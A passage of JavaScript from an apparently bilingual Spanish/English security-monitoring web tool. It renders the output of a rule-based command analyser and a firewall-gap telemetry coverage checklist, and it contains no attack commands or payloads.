      : L('No se reconoció ningún patrón de riesgo en ', 'No risk pattern recognized in ') + r.lineas + L(' línea(s).', ' line(s).');
    var nivel = r.max >= 3 ? 'alto' : r.max === 2 ? 'alto' : r.max === 1 ? 'medio' : 'bajo';
    var h = '<div class="hv-result ' + NIVEL[nivel].cls + '"><div class="hv-head"><div><b>' + esc(resumen) + '</b></div>' + tagNivel(nivel) + '</div>';
    h += '<p class="hv-consejo">' + esc(L('Sistema analizado: ', 'System analyzed: ')) + esc(so === 'auto' ? L('detección automática', 'automatic detection') : SO[so]) + '</p></div>';
    if (r.decod.length) {
      h += '<div class="card hv-dec"><h3>' + esc(L('Contenido oculto decodificado (solo lectura)', 'Hidden content decoded (read-only)')) + '</h3>';
      r.decod.forEach(function (d) { h += '<p class="muted small">' + esc(en() ? d.r.en.nombre : d.r.es.nombre) + '</p><pre class="hv-pre">' + esc(d.txt) + '</pre>'; });
      h += '</div>';
    }
    if (r.hallazgos.length) {
      h += '<div class="card"><h3>' + esc(L('Qué hace cada parte', 'What each part does')) + '</h3>';
      r.hallazgos.forEach(function (x, i) {
        var t = en() ? x.r.en : x.r.es;
        h += '<details class="hv-item" ' + (i === 0 ? 'open' : '') + '><summary>' + tagSev(x.r.sev) + ' <b>' + esc(t.nombre) + '</b> <span class="hv-mitre">' + esc(x.r.mitre.join(' · ')) + '</span></summary>' +
          '<pre class="hv-pre">' + esc(x.linea) + '</pre>' +
          '<dl class="hv-dl"><dt>' + esc(L('Qué hace', 'What it does')) + '</dt><dd>' + esc(t.que) + '</dd>' +
          '<dt>' + esc(L('Efecto simulado (no se ejecuta)', 'Simulated effect (not executed)')) + '</dt><dd>' + esc(t.efecto) + '</dd>' +
          '<dt>' + esc(L('Qué revisar en los logs', 'What to check in the logs')) + '</dt><dd>' + esc(t.revisar) + '</dd>' +
          '<dt>' + esc(L('Mitigación', 'Mitigation')) + '</dt><dd>' + esc(t.mitigar) + '</dd></dl></details>';
      });
      h += '</div>';
      h += '<div class="card"><h3>' + esc(L('Traza simulada en orden', 'Simulated trace in order')) + '</h3><p class="muted small">' + esc(L('Qué pasaría en el equipo si el comando se ejecutara. Es una explicación basada en reglas, no una ejecución.', 'What would happen on the host if the command ran. It is a rule-based explanation, not an execution.')) + '</p><ol class="hv-trace">' +
        r.hallazgos.map(function (x) { return '<li>' + esc(en() ? x.r.en.efecto : x.r.es.efecto) + '</li>'; }).join('') + '</ol></div>';
    }
    if (r.sinReconocer) h += '<p class="muted small">' + esc(L(r.sinReconocer + ' línea(s) sin patrón conocido: revísalas a mano antes de confiar en el resultado.', r.sinReconocer + ' line(s) with no known pattern: review them by hand before trusting the result.')) + '</p>';
    h += '<div class="warn hv-aviso">' + esc(L('Este análisis usa reglas y puede pasar por alto técnicas nuevas. Un comando sin patrones reconocidos no es seguro.', 'This analysis uses rules and can miss new techniques. A command with no recognized patterns is not safe.')) + '</div>';
    box.innerHTML = h;
  }

  /* ================= 3. Brechas de firewall ================= */
  var FW_KEY = 'soclens.v5.fwfuentes';
  function leerFuentes() { try { return JSON.parse(localStorage.getItem(FW_KEY) || '{}') || {}; } catch (e) { return {}; } }
  function guardarFuentes(o) { try { localStorage.setItem(FW_KEY, JSON.stringify(o)); } catch (e) { /* sin almacenamiento */ } }

  function renderFirewall(el) {
    if (!el) return;
    var sel = leerFuentes();
    var fuentes = D.FUENTES.map(function (f) {
      return '<label class="hv-check"><input type="checkbox" data-f="' + f.id + '" ' + (sel[f.id] ? 'checked' : '') + '> <span>' + esc(en() ? f.en : f.es) + '</span></label>';
    }).join('');
    var cub = 0, par = 0, sin = 0;
    var tarjetas = D.BRECHAS.map(function (b) {
      var tel = b.es.telemetria, n = tel.filter(function (x) { return sel[x]; }).length;
      var estado = n === tel.length ? 'ok' : n === 0 ? 'no' : 'par';
      if (estado === 'ok') cub++; else if (estado === 'par') par++; else sin++;
      var t = en() ? b.en : b.es;
      var etiqueta = { ok: L('Cubierta', 'Covered'), par: L('Parcial', 'Partial'), no: L('Sin cobertura', 'No coverage') }[estado];
      var cls = { ok: 'bajo', par: 'medio', no: 'crit' }[estado];
      var fuentesHtml = tel.map(function (x) {
        var f = D.FUENTES.filter(function (q) { return q.id === x; })[0];
        return '<li class="' + (sel[x] ? 'si' : 'no') + '">' + (sel[x] ? '✔ ' : '✖ ') + esc(en() ? f.en : f.es) + '</li>';
      }).join('');
      return '<article class="hv-brecha ' + cls + '" data-est="' + estado + '">' +
        '<header><div><span class="hv-mitre">' + esc(b.mitre) + '</span> <span class="muted small">' + esc(b.tactica) + '</span><h3>' + esc(t.nombre) + '</h3></div><span class="hv-badge ' + cls + '">' + esc(etiqueta) + '</span></header>' +
        '<p>' + esc(t.idea) + '</p>' +
        '<div class="hv-cols"><div><b>' + esc(L('Telemetría necesaria', 'Telemetry required')) + '</b><ul class="hv-tel">' + fuentesHtml + '</ul></div>' +
        '<div><b>' + esc(L('Dónde suele fallar', 'Where it usually fails')) + '</b><p>' + esc(t.puntos) + '</p>' +
        '<b>' + esc(L('Controles que la reducen', 'Controls that reduce it')) + '</b><p>' + esc(t.controles) + '</p></div></div></article>';
    }).join('');
    var total = D.BRECHAS.length;
    el.innerHTML = '<div class="hv-hero hv-hero-rosa"><h2>' + esc(L('Brechas de firewall: qué no estás viendo', 'Firewall gaps: what you are not seeing')) + '</h2>' +
      '<p>' + esc(L('Técnicas que usan atacantes para pasar un firewall local o en la nube, vistas desde la detección. Marca la telemetría que tienes para ver qué cobertura real tienes. No incluye pasos para ejecutarlas.', 'Techniques attackers use to get past a local or cloud firewall, seen from detection. Mark the telemetry you have to see your real coverage. It does not include steps to carry them out.')) + '</p></div>' +
      '<div class="card"><h3>' + esc(L('Mi telemetría', 'My telemetry')) + '</h3><div class="hv-checks">' + fuentes + '</div>' +
        '<p class="muted small">' + esc(L('Se guarda solo en este navegador.', 'Saved only in this browser.')) + '</p></div>' +
      '<div class="hv-kpis"><div class="hv-kpi bajo"><b>' + cub + '</b><span>' + esc(L('cubiertas', 'covered')) + '</span></div>' +
        '<div class="hv-kpi medio"><b>' + par + '</b><span>' + esc(L('parciales', 'partial')) + '</span></div>' +
        '<div class="hv-kpi crit"><b>' + sin + '</b><span>' + esc(L('sin cobertura', 'no coverage')) + '</span></div>' +
        '<div class="hv-kpi"><b>' + total + '</b><span>' + esc(L('técnicas en total', 'techniques in total')) + '</span></div></div>' +
      '<div class="hv-grid">' + tarjetas + '</div>';
    el.querySelectorAll('[data-f]').forEach(function (c) {
      c.addEventListener('change', function () { var o = leerFuentes(); o[c.dataset.f] = c.checked; guardarFuentes(o); renderFirewall(el); });
    });
  }

  /* Botones de la portada: data-go cambia de pestaña, data-click dispara un control existente. */
  document.addEventListener('click', function (e) {
    var t = e.target;
    if (!t || !t.closest) return;
    var g = t.closest('[data-go]');
    if (g && typeof window.showTab === 'function') { window.showTab(g.dataset.go); return; }
    var k = t.closest('[data-click]');
    if (k && k.dataset.click === 'file') { var f = document.getElementById('file'); if (f) f.click(); }
  });

  /* ================= API pública ================= */
  window.SOC_HERR_UI = {
    render: function (tab) {
      if (tab === 'analiza') renderAnaliza($('t-analiza'));
      else if (tab === 'sandbox') renderSandbox($('t-sandbox'));
      else if (tab === 'fw') renderFirewall($('t-fw'));
    },
    _analizarUrl: analizarUrl,
    _analizarCorreo: analizarCorreo,
    _analizarComandos: analizarComandos
  };
})();
